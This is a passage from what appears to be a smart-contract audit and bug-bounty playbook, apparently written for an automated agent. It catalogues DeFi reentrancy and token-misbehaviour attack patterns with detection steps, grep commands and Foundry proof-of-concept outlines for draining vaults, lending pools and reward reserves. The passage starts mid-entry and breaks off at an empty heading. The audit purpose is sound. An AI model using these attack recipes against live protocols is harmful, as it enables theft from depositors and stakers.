  1. Identify the vault's `asset` token; look it up in the ERC-777 token registry or check for `ERC777` / `IERC777` in its source.
  2. In `deposit(assets, receiver)`: is `_mint(shares, receiver)` called BEFORE `transferFrom(sender, vault, assets)`? If yes: reentrant `tokensToSend` fires during transfer; shares already minted → attacker can call `redeem()` in the hook.
  3. In `withdraw(assets, receiver, owner)`: is `_burn(shares, owner)` called AFTER `transfer(receiver, assets)`? If yes: reentrant `tokensReceived` hook fires post-transfer; shares not yet burned → can call `withdraw()` again.
  4. Check for `nonReentrant` on `deposit`/`withdraw`/`redeem` — absence confirms exploitability.
- **RUN-IT (PoC):** Foundry fork; deploy `MaliciousReceiver` implementing `IERC777Recipient` registered via ERC-1820. In `tokensReceived`, call `vault.redeem(shares, attacker, attacker)`. Assertion: `attacker.balance > initial + fees`.

---

### E12.4 — ERC-1155 batch-callback reentrancy in Pendle-style yield-token staking

- **Finds:** Protocol staking or accounting Pendle PT/YT (ERC-1155) calls `safeTransferFrom` or `safeBatchTransferFrom` to the user during unstake/harvest before settling internal accounting → the ERC-1155 callback (`onERC1155Received` or `onERC1155BatchReceived`) re-enters a staking or reward function → double-credit, inflated stake share, or cross-position drain via batch ID confusion
- **Where / trigger:** Staking or yield-accounting protocols that accept ERC-1155 tokenized positions: Pendle PT/YT tokens (each maturity = distinct `tokenId`), ERC-1155 game assets, Uniswap V3 NFT positions (also ERC-1155 compatible). Two distinct sub-patterns — (a) **single-transfer**: `safeTransferFrom(vault, user, id, amount, data)` fires `onERC1155Received` on user BEFORE internal stake record is cleared → user re-enters `stake()` or `claimRewards()` with inflated balance; (b) **batch-transfer**: `safeBatchTransferFrom(vault, user, ids[], amounts[], data)` fires `onERC1155BatchReceived` ONCE for the whole batch — attacker supplies a crafted `ids[]` array containing a legitimate position ID AND an extra synthetic ID; the callback fires mid-batch-transfer and can re-enter `unstake(legitimateId)` again while the batch transfer for that id has not yet fully resolved.
- **Edge angle:** Three properties make this consistently missed: (1) The callback is on the *recipient* side, not the sender — most reentrancy mental models look for an outbound ETH or ERC-20 transfer; the ERC-1155 spec mandates an inbound callback. (2) The *batch* variant triggers a single callback that crosses multiple token IDs — a staking contract that checks `nonReentrant` on its per-ID paths but not on the batch dispatch has an asymmetry identical to E12.2. (3) Pendle-staking protocols (Penpie root cause) used ERC-1155 YT/PT tokens, but the post-mortem focused on the Pendle SY `claimRewards` callback — ERC-1155 batch dynamics are under-documented in existing analyses.
- **Detection steps:**
  1. Find every `safeTransferFrom` and `safeBatchTransferFrom` in the staking/reward/unstake paths where `to` is a user-supplied address.
  2. For each: does internal accounting update BEFORE or AFTER the transfer call? If AFTER → vulnerability window.
  3. Build the callback graph: if `onERC1155Received` / `onERC1155BatchReceived` is implemented on any contract that can be used as a staker, what protocol functions can be called from within it?
  4. For batch transfers: does the contract's `nonReentrant` guard apply to the batch dispatch function, or only to individual token-ID functions? A guard on `unstake(uint256 id)` does NOT protect `batchUnstake(uint256[] ids)` if they share a reentrancy flag stored per-ID rather than globally.
  5. Check for Pendle integration: `grep -r "IPendleYT\|IPendle\|onERC1155" src/` — trace the full callback chain from `SY.claimRewards()` through any `safeBatchTransferFrom` back to the staking contract.
  6. Verify: does the protocol emit a balance snapshot BEFORE the batch transfer that is used INSIDE the callback? If `_balanceBefore = stakeOf[user]` is read before the batch and the callback can modify `stakeOf[user]`, the snapshot is stale.
- **RUN-IT (PoC):** Foundry fork targeting the staking contract; deploy `MaliciousBatchReceiver` implementing `onERC1155BatchReceived`; inside the callback, re-enter `staking.stake(legitimateId, amount)` with a flash-borrowed position; assert final reward-claim balance exceeds legitimate entitlement. For the batch-ID variant: supply `ids = [legitimateId, legitimateId]` in a single batch — if the contract doesn't deduplicate, the callback sees two transfers for the same ID and can double-claim.

**Source:** https://www.quillaudits.com/blog/hack-analysis/penpie-protocol-exploit

---

### E12.5 — ERC-721 `onERC721Received` reentrancy: multi-path re-entry in NFT lending and flash-loan protocols

- **Finds:** (a) NFT collateral lending: `loan.repay()` returns NFT to borrower via `safeTransferFrom` BEFORE clearing `loan.active` → borrower's `onERC721Received` hook takes a second loan against the same NFT. (b) NFT flash-loan: protocol lends NFT to borrower via `safeTransferFrom`, borrower's hook lists the NFT on a marketplace or re-pledges it to a second lending protocol within the callback window — when the flash loan callback ends, the NFT is held by two protocols simultaneously. (c) Liquidation re-list: liquidator receives the NFT via `safeTransferFrom` in `seize()` BEFORE the protocol records the collateral as seized — liquidator's `onERC721Received` re-lists the NFT on the SAME protocol as collateral for a new loan against the un-seized position.
- **Where / trigger:** NFT-collateral lending protocols (BendDAO, NFTfi, Arcade, ParaSpace), NFT flash-loan vaults (NFTX, Bend flash), any marketplace that accepts NFT deposits via `safeTransferFrom`. Key patterns: `loan.repay()` calling `nft.safeTransferFrom(vault, borrower, tokenId)` and THEN setting `loan.active = false`; `flashLoan(tokenId)` implementations where the NFT is transferred to the borrower at the start of the flash-loan callback; `seize(borrower, tokenId)` implementations where the liquidator receives the token before the collateral record is deleted.
- **Edge angle:** Three non-obvious dimensions: (1) **Flash-loan re-pledge**: unlike ERC-20 flash loans where the amount is checked at callback END, some NFT flash-loan implementations check NFT ownership at callback end — but they check `ownerOf(tokenId) == vault`, not that the NFT hasn't been re-pledged elsewhere DURING the callback. A re-pledged NFT can be returned to the vault in time for the final check while a second protocol has a live loan against it. (2) **Seize path vs. repay path**: CEI analysis almost always focuses on `repay`; `seize`/`liquidate` is a separate code path that may have a different transfer ordering. These are written and audited at different times and often have inconsistent ordering. (3) **Marketplace integration**: when a liquidated NFT is immediately listed on OpenSea/Blur during `onERC721Received`, the listing creates a new entry in the marketplace's order book before the lending protocol records the seizure — if the marketplace allows borrowing against listed NFTs, the cross-protocol state is inconsistent.
- **Detection steps:**
  1. Find ALL `safeTransferFrom(from, to, tokenId)` calls in `repay`, `liquidate`, `seize`, `flashLoan`, and `foreclose` functions where `to` is user-controlled.
  2. For EACH such call: is the loan/position status written BEFORE or AFTER the `safeTransferFrom`? Draw the CEI boundary explicitly.
  3. For flash-loan paths: what condition is checked at the END of the callback to verify the flash loan was repaid? Is it purely `ownerOf(tokenId) == vault`? If yes — can the NFT be returned to the vault while simultaneously listed elsewhere?
  4. For the seize path: does `liquidate` / `seize` have the same `nonReentrant` guard as `repay`? Check both.
  5. Simulate the callback: if `onERC721Received` calls `lendingProtocol.borrow(tokenId, maxAmount)`, does the protocol's guard on `borrow` check the same reentrancy flag as `repay`? Cross-function reentrancy guards are the gap (per E12.2).
  6. For NFT protocols with multiple token standards: does the `safeTransferFrom` path apply equally to ERC-721 and ERC-1155? Some protocols support both but guard them inconsistently.
- **RUN-IT (PoC):** Foundry fork; implement `onERC721Received` that re-calls `lending.borrow(tokenId, MAX)` (for repay path) or `lending.borrow(tokenId, MAX)` via a second protocol (for seize path); assert attacker's ETH balance > initial deposit + NFT value. For the flash-loan re-pledge: in `onERC721Received`, call `secondLending.depositCollateral(tokenId)` and `secondLending.borrow(MAX_ETH)`; at callback end return NFT to vault (via `safeTransferFrom` back); assert attacker holds borrowed ETH from second protocol and vault's final-check passes.

---

### E12.6 — CosmWasm IBC-hook / SubMsg reply reentrancy (Cosmos ecosystem)

- **Finds:** IBC timeout callback processed via `ibc-hooks` middleware triggers a CosmWasm SubMsg that recursively replays the OnTimeout handler before the packet commitment is deleted → infinite mint of IBC-bridged tokens from escrow
- **Where / trigger:** Any Cosmos chain running `ibc-go` with `ibc-hooks` middleware (Terra, Osmosis, Injective, Neutron, Noble). The pattern: `OnTimeout` calls a CosmWasm contract hook; that contract returns a `SubMsg` pointing back to `MsgTimeout`; the escrow deletion happens *after* the SubMsg completes → reentrancy window.
- **Edge angle:** EVM-auditors completely skip Cosmos ecosystem. IBC-hooks reentrancy required understanding of Cosmos SDK message dispatch, CosmWasm SubMsg reply lifecycle, and the ICS-20 escrow deletion ordering — a stack almost no EVM-trained auditor knows. GHSA-j496-crgh-34mx was a critical with no on-chain exploitation on most chains (except Terra which didn't patch). HackerOne program paid out for the disclosure.
- **Detection steps:**
  1. Check chain's `app.go`: is `ibchooks.NewIBCHooksMiddleware(...)` wired into the IBC stack?
  2. Find the CosmWasm hook contract triggered on `OnTimeout`; check if it issues `SubMsg::ReplyOn::Always` or `SubMsg::ReplyOn::Success` that could target IBC or escrow addresses.
  3. Read `ibc-go`'s `OnTimeoutPacket` implementation: does it delete packet commitment BEFORE or AFTER executing the hook?
  4. Check the chain's `ibc-go` version: pre-patch versions have the delete-after-hook ordering.
- **RUN-IT (PoC):** Requires a local Cosmos chain devnet with `ibc-hooks` enabled and two connected chains (hermes relayer). Deploy malicious CosmWasm contract returning recursive SubMsg. NOT fork-testable on Foundry — use `wasmd` local testnet. Assert IBC denom supply on receiving chain exceeds locked amount on sending chain.

**Source:** https://github.com/cosmos/ibc-go/security/advisories/GHSA-j496-crgh-34mx | https://www.asymmetric.re/blog/cosmos-ibc-reentrancy-infinite-mint

---

### E12.7 — Cross-protocol read-only reentrancy: protocol B reads stale `totalAssets()` from ERC-4626 during withdrawal

- **Finds:** Protocol B (oracle, aggregator, lending) calls `vault.totalAssets()` or `vault.convertToAssets(shares)` to price vault shares as collateral; attacker triggers `vault.withdraw()` which emits ETH/token callback mid-execution → `totalAssets()` returns stale inflated value → protocol B allows over-borrowing
- **Where / trigger:** Lending protocols accepting ERC-4626 vault shares as collateral and computing collateral value via `convertToAssets()`. The vault itself may hold ETH, or its underlying strategy may call external tokens with transfer hooks.
- **Edge angle:** This is the "Curve oracle" pattern generalized to ANY ERC-4626 vault. Most auditors check Curve specifically but don't recognize that the same `view-during-callback` window exists in any vault that makes external calls before updating internal accounting. As ERC-4626 becomes the dominant vault standard, this attack surface multiplies.
- **Detection steps:**
  1. Find all uses of `vault.totalAssets()` / `vault.convertToAssets()` / `vault.pricePerShare()` as an oracle feed.
  2. For each vault: trace `withdraw` / `redeem` → does it call any external contract before updating `totalAssets`? (e.g. pulling from a strategy, unwrapping stETH)
  3. Check if the external call is to a token/contract that can execute arbitrary code in the caller's context (ETH transfer, ERC-777, Curve remove_liquidity).
  4. Identify the inconsistency window: is `totalAssets` stale (higher than real) during the callback?
- **RUN-IT (PoC):** Foundry fork; implement `receive()` that calls `lendingProtocol.borrow(MAX_AMOUNT)` using vault shares as collateral (value read via `convertToAssets` during callback window). Assert `borrowed > collateral_real_value`.

---

### E12.8 — Flash-liquidation re-entry: borrow-capacity exploited during mid-liquidation debt-clearance window

- **Finds:** Lending protocol's `liquidate()` executes a flash swap or flash loan (to source the debt repayment token), repays the borrower's debt inside the swap callback, and then — inside that SAME callback before the collateral has been seized and transferred — the attacker re-enters `borrow()`. At the moment of re-entry, the debt is recorded as zero (just repaid) but the collateral is still posted (not yet released), so `healthFactor` returns a falsely healthy position. Attacker borrows again using the same collateral without providing new capital.
- **Where / trigger:** Lending protocols where the liquidation path uses a flash swap (e.g. Uniswap V2/V3 `uniswapV2Call` / `uniswapV3SwapCallback`) to fund debt repayment WITHOUT first seizing and locking the collateral. The critical ordering: `(1) flashSwap → (2) repayDebt[borrower] := 0 inside callback → (3) re-enter borrow() → (4) collateral finally seized outside callback`. Step 3 is the attack window — debt is zero but collateral still registered.
- **Edge angle:** DISTINCT from E12.2 (Penpie cross-function: same-protocol internal accounting asymmetry across harvest/deposit functions) and E12.3 (Cream ERC-777: the vault's underlying asset itself carries a hook that fires during transfer). Here the vector is a FLASH LIQUIDATION CALLBACK over an EXTERNAL SWAP PROTOCOL — the reentrancy crosses from the DEX's swap callback into the lending protocol's borrow path. The Cream ERC-777 attack is often cited for this class but conflates two different mechanisms: (a) the ERC-777 hook-based double-borrow (E12.3) and (b) the flash-liquidation repay-then-re-borrow window (this child). These have different detection signatures. §6 dedup note: E12.8 should be cross-referenced to E12.2 (same-protocol inconsistency) and E12.3 (ERC-777 hook), but it is NOT redundant — the attack surface is the liquidation callback, not the harvest path or the vault asset.
- **Detection steps:**
  1. Find all `liquidate()` / `seize()` / `liquidatePosition()` functions that execute flash swaps or call external swap routers.
  2. Map the callback function (`uniswapV2Call`, `uniswapV3SwapCallback`, `pancakeCall`, Aave `executeOperation`): inside the callback, does the protocol call `repay(borrower, debt)` or modify the borrower's debt record?
  3. BETWEEN the repay call and the collateral-seize call inside the callback — is there any re-entry opportunity? Specifically: can the callback call `borrow(borrower, newAmount)` using the freshly-zeroed debt position?
  4. Verify `nonReentrant` is consistently applied to ALL of: `liquidate`, `borrow`, `repay`, `withdraw`, `deposit`. A guard on `liquidate` does NOT prevent re-entry into `borrow` if `borrow` is unguarded.
  5. If the protocol uses `nonReentrant` on ALL these, check that the lock storage slot is correct — some implementations use a per-market lock that doesn't span across markets, permitting cross-market re-entry.
  6. Test with an impossible value: call `borrow(MAX_UINT)` inside a flash-repay callback; if the protocol accepts it, the collateral-not-yet-seized window is real.
- **RUN-IT (PoC):** Foundry fork; implement `uniswapV2Call(address, uint, uint, bytes)` that: (1) calls `lending.repay(borrowerAddr, fullDebt)` → borrower debt is cleared; (2) immediately calls `lending.borrow(borrowerAddr, fullCollateralValue)` → assert it succeeds with `healthFactor` appearing 1.0 (debt=0, collateral still there); (3) after re-borrow, repay the Uniswap flash swap from the freshly borrowed funds. Assert: attacker ends with `newBorrowAmount - flashFee > 0` net profit at the expense of the protocol's LP pool.

---

## E14 — Malicious / non-standard token composition

> **Why this cluster matters:** Token behavior assumptions are baked deep into protocol accounting — often in functions written months before the token integration. Each child below targets a specific non-standard behavior class. The edge is that these only surface when tested with the *actual misbehaving token* on a mainnet fork; pure static analysis shows nothing because the token's `transfer()` *looks* like a normal ERC-20.

> **⚠ FLOOR, not ceiling.** Before the children below, run the GENERATOR for THIS target: enumerate THIS integration's FULL token set and cross-reference EACH token against the **d-xyz/weird-erc20** catalog (https://github.com/d-xyz/weird-erc20) — every weird-behavior class listed there is a candidate finding against this protocol. The children below cover the highest-yield behaviors proven on real bounties but are NOT exhaustive: d-xyz/weird-erc20 documents 30+ distinct token misbehavior classes and only a subset appear here. A clean run on all N children is necessary but never sufficient. After the child sweep, for every token in scope: (1) check if it is a proxy (upgradeable semantics), (2) check if it has a fee switch (currently-zero but settable), (3) check if it has a secondary entry-point address, (4) verify behavior on zero-amount transfers. These four checks catch the classes most commonly missed by the children.

---

### E14.1 — Fee-on-transfer: received amount ≠ sent amount → silent under-accounting

- **Finds:** Protocol records `amount` sent but only receives `amount * (1 - fee)` → vault/pool appears to hold more than it does → share inflation, under-collateralized loans, bad withdrawal math
- **Where / trigger:** Any `deposit(amount)` / `addLiquidity(amount)` / `repay(amount)` where the contract does `balancesBefore = balance(); transferFrom(user, this, amount); balancesAfter = balance()` and uses `amount` rather than `balancesAfter - balancesBefore` for share calculation. Common fee-on-transfer tokens: PAXG (0.02%), DEFLECT, SafeMoon-clones, STA token (used in Balancer exploit), many meme tokens.
- **Edge angle:** The vulnerability is invisible in code — `transferFrom` looks correct. Only visible when you know the token charges a fee. Reviewers routinely pass this unless they manually test with real token instances. The Balancer STA exploit ($500k 2020) was exactly this pattern — still appearing in new protocols in 2024.
- **Detection steps:**
  1. `grep -r "transferFrom\|safeTransferFrom" src/ --include="*.sol"` — find all pulls.
  2. For each: does the protocol use the `amount` parameter directly for accounting, or does it compute `balanceAfter - balanceBefore`?
  3. Cross-reference: does the token being integrated appear in fee-on-transfer token lists? (PAXG, DEFLECT, any token with `_takeFee` in source)
  4. Look for functions accepting arbitrary token addresses (router aggregators, generic vault adapters) — these accept ANY token including fee-charging ones.
- **RUN-IT (PoC):** Foundry fork using PAXG or deploy a mock FOT token with 1% fee:
  Assert: the protocol's totalAssets() < sum of all share redemption values.

---

### E14.2 — Rebasing token: balance changes without transfer events → share math drift / insolvency

- **Finds:** Protocol caches `balanceOf(user)` or `totalSupply()` at deposit time; rebasing event changes the underlying balance; protocol's share-to-asset ratio becomes permanently wrong → under/over-collateralization or locked funds
- **Where / trigger:** Vaults or lending protocols accepting stETH, aTokens, amplTokens, or any ERC-20 with an external `rebase()` call. Two directions: positive rebase (supply grows, protocol records stale lower balance → undercounts collateral; honest but creates inflated borrowing power for stale-state exploits) and negative rebase (supply shrinks, protocol records stale higher balance → borrower appears solvent when they're not).
- **Edge angle:** Rebasing tokens are specifically excluded from many ERC-4626 "best practice" guides, but integrations still happen. The key insight: `balanceOf` is not monotonic. Any caching of `balanceOf` between blocks is wrong. Auditors check for rebasing tokens in token flow but miss the case where the protocol caches the amount at deposit time and uses it for health checks later.
- **Detection steps:**
  1. Find all state variables that store `amount` deposited by a user (e.g. `userDepositAmounts[user]`).
  2. Check if these are used for health-factor / collateral-value calculations rather than re-reading `token.balanceOf(vault)`.
  3. Test: if stETH rebases upward by 0.3% overnight, does `collateralValue(user)` reflect the new balance or the stale deposit amount?
  4. Check whether the protocol wraps stETH into wstETH at deposit — if yes, rebasing is handled. If it accepts stETH directly and caches amounts, the bug exists.
- **RUN-IT (PoC):** Foundry fork; simulate stETH rebase via `vm.store` on the `_totalShares` / `_totalPooledEther` slots; assert `lending.healthFactor(borrower)` changes unexpectedly — either enabling new borrows (positive rebase not counted) or triggering spurious liquidations (negative rebase overcounted).

---

### E14.3 — Missing return value / return-false-no-revert: silent transfer failure

- **Finds:** Protocol calls `token.transfer()` / `token.transferFrom()` without `SafeERC20`; token returns `false` (ZRX, BAT) or returns nothing (USDT, BNB); call appears to succeed → protocol continues as if funds moved when they didn't → accounting desync, locked collateral, double-claim
- **Where / trigger:** Any `transfer` or `transferFrom` call NOT using `SafeERC20.safeTransfer` / `safeTransferFrom`. Particularly dangerous in: reward distribution (payment appears to succeed, reward balance not decremented), collateral release (appears released, still held), flash loan repayment (appears repaid, vault not refilled).
- **Edge angle:** This is a "crowded" finding class for ERC-20 tokens in general, BUT it becomes a unique EDGE finding when it occurs in ERC-4626 `withdraw` / flash loan callbacks where the accounting consequences are severe (insolvency rather than mere failed transfer). Also fresh target: newer protocols on alt-L2s that re-implement token handling from scratch rather than importing OZ.
- **Detection steps:**
  1. `grep -r "\.transfer(\|\.transferFrom(" src/ --include="*.sol" | grep -v "Safe"` — find bare calls.
  2. For each: check the ABI of the specific token being called. Is return value captured? Is there a `require(success)` check?
  3. Focus on paths where a failed transfer doesn't revert but state is written anyway.
- **RUN-IT (PoC):** Deploy a mock token that returns `false` from `transfer()`; call `vault.withdraw()`; assert the vault's internal `totalAssets` is decremented but the attacker's token balance did not increase AND they can claim again.

**Source:** https://medium.com/@JohnnyTime/why-you-should-always-use-safeerc20-94f44aa852d8

---

### E14.4 — Token blacklist / admin-pause: liquidation DoS → bad debt accumulation

- **Finds:** Lending protocol's liquidation function transfers a blacklisted token (USDC, USDT) to the liquidator or the vault → entire `liquidate()` call reverts → undercollateralized position cannot be closed → protocol accumulates bad debt
- **Where / trigger:** Any protocol that (a) uses USDC or USDT as collateral or debt token, (b) transfers TO the liquidator (not from), and (c) does not pre-check blacklist status or wrap in try/catch. Also: AMMs that distribute fees in USDC — a blacklisted LP cannot claim fees, but worse: if the pool itself gets blacklisted (e.g. after a hack), the entire pool becomes non-functional.
- **Edge angle:** The "blacklist DoS" is often dismissed as "low" or "informational" in audits because "only Circle/Tether can do this." But: (1) the TRIGGER is not the blacklisting of the attacker — it's the blacklisting of the *protocol contract itself* (which can happen if the protocol is hacked and Circle responds), and (2) the attacker can FORCE a blacklisting by routing stolen funds through the protocol to make Circle freeze the contract address. This is the truly under-hunted variant.
- **Detection steps:**
  1. Find `liquidate()` / `seize()` / `repay()` functions that transfer USDC/USDT to the caller or to a collateral registry.
  2. Check: what happens if `transfer()` reverts? Does the entire liquidation fail? Is there a try/catch?
  3. Check: is the protocol's own address potentially blacklistable? (If the protocol ever held stolen assets, yes.)
  4. Simulate: `vm.store` on the USDC `_blacklisted` mapping to blacklist the protocol address; call `liquidate()`; assert revert.
- **RUN-IT (PoC):** Foundry fork; `stdstore.target(USDC).sig("isBlacklisted(address)").with_key(protocolAddr).checked_write(true)`; call `lending.liquidate(unhealthyBorrower)`; assert revert + unhealthy position persists.

---

### E14.5a — Flash-mintable collateral: permissionless supply inflation via ERC-3156 (PAYABLE)

- **Finds:** Protocol accepts as collateral (or prices via spot/short-TWAP) a token that exposes a permissionless `flashMint()` or `flashLoan()` (ERC-3156 `maxFlashLoan > 0`). Attacker flash-mints to inflate the token's circulating supply — and thus spot/short-TWAP price — within one block, borrows the maximum against the inflated collateral value, repays the flash-mint within the same transaction, and exits with bad debt left in the protocol.
- **Where / trigger:** Lending protocols pricing collateral via (a) spot price (Uniswap SPOT — 1-block exploitable), (b) Uniswap V2/V3 TWAP with window ≤ 10 minutes (front-runnable drip over multiple blocks), or (c) Chainlink price feed with a heartbeat > 1 block (stale during flash execution). Tokens with permissionless flash-mint: DAI (`DaiFlashMint.flashLoan`, `maxFlashLoan = type(uint256).max`), USDC flash loans via Aave, any ERC-3156 wrapper, WETH-style deposit/withdraw with no cap. Check: `token.maxFlashLoan(address(token)) > 0`.
- **Edge angle:** E14.5b (owner-mint) requires a privileged key compromise; this child requires NOTHING but calling `flashMint()`. The victim gate is unambiguous: the bad debt is borne by LP depositors, not the attacker. The key detection insight is the ORACLE TYPE — a Chainlink feed that updates every 1 hour is safe only if the TWAP cannot be meaningfully moved within 1 hour; a spot feed is 1-block exploitable regardless of market cap. Auditors often note "flash-mintable token" but stop short of tracing whether the oracle responds within the flash-mint window.
- **Detection steps:**
  1. For each collateral token: call `token.maxFlashLoan(address(token))`. If `> 0`, the token is flash-mintable.
  2. Identify the oracle type: spot AMM (`getAmountsOut`) = immediately exploitable; TWAP-Uniswap V2 (`TWAP window`) = exploitable via slow drip; Chainlink = check heartbeat, check whether protocol uses `latestAnswer` (potentially stale) or `latestRoundData` with freshness check.
  3. Compute: `maxFlashMint / currentCirculatingSupply` — what multiple of current supply can an attacker flash-mint? If 10× or more, the spot/short-TWAP move is material.
  4. Trace the liquidation path: after the flash-mint drives the price up, borrower posts flash-minted tokens as collateral and borrows `stableAsset`; price returns to normal after same-block flash-mint repayment; is the `stableAsset` recoverable? If the protocol uses spot price AT BORROW TIME with no time-weighted average, no.
- **RUN-IT (PoC):** Foundry mainnet fork; (1) `flashMint(10 × circulating supply)`; (2) inside callback: `protocol.depositCollateral(flashMintedAmount)` + `protocol.borrow(stableAsset, max)`; (3) repay flash-mint; (4) advance 1 block; (5) assert `protocol.healthFactor(attacker) < 1` (loan is underwater) AND `protocol.totalBadDebt() > 0`. Assert victim = LP depositors, attacker holds the borrowed stableAsset.

---

### E14.5b — Owner/insider-mintable collateral: privileged supply inflation

- **Finds:** Protocol accepts a collateral token where the token's `mint(address, uint256)` is callable by an `onlyOwner` / role-gated address with no cap or timelock. A rogue, compromised, or negligent minter dilutes the token's value faster than the oracle price catches up → protocol accumulates bad debt from undercollateralized positions.
- **Where / trigger:** Governance tokens, synthetic tokens, and LP tokens where minting is admin-controlled. Look for `mint(address to, uint256 amount)` with `onlyOwner` / `onlyMinter` and no `maxSupply` or `mintingCap` enforcement.
- **⚠ VICTIM-GATE LABEL — READ BEFORE FILING EXTERNALLY:** This child requires a PRIVILEGED-KEY PRECONDITION (the owner or minter role must be compromised or act maliciously). This FAILS §2 victim-gate item 4 for external bounty programs (Immunefi, HackenProof). **DO NOT SUBMIT to external bounty programs as an unprivileged exploit.** Keep for internal hardening per `feedback_never_excuse_fund_loss_as_intended`. Mitigations for internal hardening: mint timelock, supply cap, oracle circuit-breaker that pauses borrowing when supply deviates > N% in 24 hours.
- **Lesson the split teaches:** The SAME economic outcome (collateral inflation → bad debt) is externally payable (E14.5a: flash-mint, permissionless) or internal-hardening-only (E14.5b: owner-mint, privileged). The difference is entirely WHO CAN PULL THE TRIGGER. Encode this fork explicitly so an agent cannot blur the two when reporting.

---

### E14.6 — Non-standard decimals: extreme rounding or arithmetic overflow

- **Finds:** Token with 0, 1, 2, or 27+ decimals breaks share math, interest calculations, or price feed scaling → rounding to zero destroys precision → attacker exploits inflated shares or zero-cost borrows
- **Where / trigger:** Protocols that compute `amount * price / 10**decimals` without normalizing decimals first. Tokens with 0 decimals: some wrapped NFTs, EURS (2 decimals). Tokens with 27 decimals: rare but exist in newer ecosystems. The danger: `amount * 1e18 / 10**27` overflows uint256 for any non-trivial amount.
- **Edge angle:** Static analysis won't catch this — it's a runtime numeric property. Most auditors test with 18-decimal tokens. The bug only surfaces when actually integrating a 6-decimal (USDC) or 8-decimal (WBTC) token on protocols that assume 18, or when a 0-decimal token is used as collateral.
- **Detection steps:**
  1. For every arithmetic expression involving `decimals()` or hardcoded `1e18`: trace the token source and verify actual decimal count.
  2. Check `price * amount / 10**decimals` — does this overflow or round to zero for edge-case decimal values?
  3. Look for `decimals() == 0` or `decimals() > 18` in token list — these are the overflow/underflow cases.
- **RUN-IT (PoC):** Deploy token with `decimals() = 0`; deposit 1 unit; assert share calculation gives unexpectedly large or zero shares; attempt to withdraw more than deposited.

---

### E14.7 — ERC-777 `tokensToSend` hook in staking reward-distribution paths (distinct from E12.3 vault reentrancy)

- **Finds:** Staking or reward-distribution contract sends ERC-777 reward tokens to a user via `rewardToken.transfer(user, pendingAmount)` or `safeTransfer(user, pendingAmount)` BEFORE updating the user's reward-debt accounting (`userRewardDebt[user]`, `lastClaimed[user]`). The user's `tokensToSend` hook (registered via EIP-1820) fires mid-transfer and re-enters `claimReward()`, which at that moment still reads the stale (un-updated) reward debt → double-claim drains the staking reward pool.
- **Where / trigger:** Staking contracts with a `claimReward()` / `harvest()` / `getReward()` function that calls `transfer(user, pending)` before writing `userRewardDebt[user] += pending`. Also: any yield aggregator that auto-compounds ERC-777 reward tokens by calling `transfer` to an attacker-controlled strategy contract. The pattern is separate from E12.3, which targets the vault's UNDERLYING DEPOSIT ASSET during deposit/withdraw — here the ERC-777 token is the REWARD ASSET, and the callback fires during reward distribution, not during deposit or withdrawal of principal.
- **Edge angle:** §6 dedup note: E14.7 (reward path) is DISTINCT from E12.3 (vault asset path) despite using the same ERC-777 hook mechanism. In E12.3 the attacker can steal principal (vault shares); in E14.7 the attacker drains the reward reservoir (separate from principal accounting). Both should be checked on any ERC-777 integration — they have different victim sets (E12.3 victim = depositors; E14.7 victim = reward pool / other stakers). The detection check is the same (EIP-1820 registry), but the code path is different (deposit/withdraw functions vs. claim/harvest functions). Key runtime discriminator: `IERC1820Registry(0x1820a4B7618BDE71Dce8cdc73aAB6C95905faD24).getInterfaceImplementer(token, keccak256("ERC777TokensSender"))` — if non-zero, the token has a registered sender hook; check if any staking/reward function calls `transfer(user, ...)` with this token before settling accounting.
- **Detection steps:**
  1. Identify the reward token: is it ERC-777? Check for `IERC777` / `ERC777` in source OR call EIP-1820 registry: `registry.getInterfaceImplementer(rewardToken, keccak256("ERC777TokensSender"))`.
  2. Find ALL `rewardToken.transfer(user, amount)` / `safeTransfer(user, amount)` calls in `claimReward`, `harvest`, `getReward`, `exit`.
  3. For each: is `userRewardDebt[user]` (or `rewardPerTokenPaid[user]` / `lastClaimed`) updated BEFORE or AFTER the transfer? Before = safe (CEI); after = vulnerable.
  4. Check `nonReentrant` on the claim function. Its absence confirms exploitability; its presence prevents the attack even if ordering is wrong.
  5. Runtime check: call `registry.getInterfaceImplementer(attacker, keccak256("ERC777TokensSender"))` — if attacker has registered a hook, the hook fires when the protocol sends them reward tokens. Simulate this in the PoC.
- **RUN-IT (PoC):** Foundry fork; deploy `MaliciousRecipient` that registers itself via EIP-1820 as `ERC777TokensSender`; in `tokensToSend()`, re-call `staking.claimReward()` with `address(MaliciousRecipient)` as the staker; assert `MaliciousRecipient.rewardReceived > pendingRewardAtEntry × 2` (double-claim). Assert the staking pool's reward balance is drained, with honest stakers unable to claim their remaining rewards. Victim gate: victim = honest stakers and the reward reserve, not the attacker.

---

### E14.8 — Permit front-running, DAI-vs-2612 shape mismatch, and cross-chain message-triggered approvals (live angles only)

- **Finds:** Three live sub-patterns that the "classic approve(0)/approve(max) double-spend" base class has collapsed into one confusingly dead finding: (a) **Permit griefing**: attacker front-runs a user's `permitTransferFrom` call with the same signature to make the user's atomically-planned `permit + action` transaction revert at the permit step — griefing without theft, but enough to permanently DoS a victim's position on a 7-day maturity deadline. (b) **DAI-vs-EIP-2612 shape mismatch**: protocols that accept "any permit" without knowing which variant — DAI-style `permit(holder, spender, nonce, expiry, allowed, v, r, s)` has `bool allowed` instead of `uint256 value`; a protocol that interprets `allowed` as `value` allows an attacker to call `permit(victim, protocol, nonce, expiry, true_as_1, v, r, s)` to set allowance to 1 wei instead of the expected MAX, causing the subsequent `transferFrom` to revert with a silent under-allowance. (c) **Cross-chain message-triggered approval**: a bridge or cross-chain executor delivers an `approve` message on-chain (block N) but the corresponding `transferFrom` execution is a separate message delivered on block N+1 — MEV bot front-runs the `transferFrom` between the two blocks by using the same approval for a competing `transferFrom(victim, attacker, amount)`.
- **Where / trigger:** (a) Protocols using Permit2 or EIP-2612 `permit()` in "permit + action" atomic patterns where the permit signature has a finite `deadline` — permitting first in a separate tx is safe; the vulnerability is when the permit is reused by a griefing front-runner. (b) Generic "universal permit" adapters (often in DEX aggregators) that call `permit(...)` with positional argument decoding regardless of token type. (c) Cross-chain governance executors, bridge message processors, and LayerZero OFT permit handlers where approve and spend are separate messages.
- **Edge angle:** The classic ERC-20 double-approve front-run (approve(0) then approve(MAX)) is effectively extinct — SafeERC20 `forceApprove` is universal in modern code. The live edge is: (a) griefing via permit-front-run is a LIVENESS attack, not a theft — it passes the victim-gate only if it causes provable loss (missed liquidation deadline, stranded collateral on expiry). File at MEDIUM with concrete loss scenario. (b) DAI-vs-2612 mismatch is almost always a solo find — it requires knowing both permit shapes exist AND that the integration uses positional rather than typed decoding. (c) Cross-chain approval races are HIGH if the window between approve and spend delivery is predictable (e.g. fixed block delay in a bridge).
- **Detection steps:**
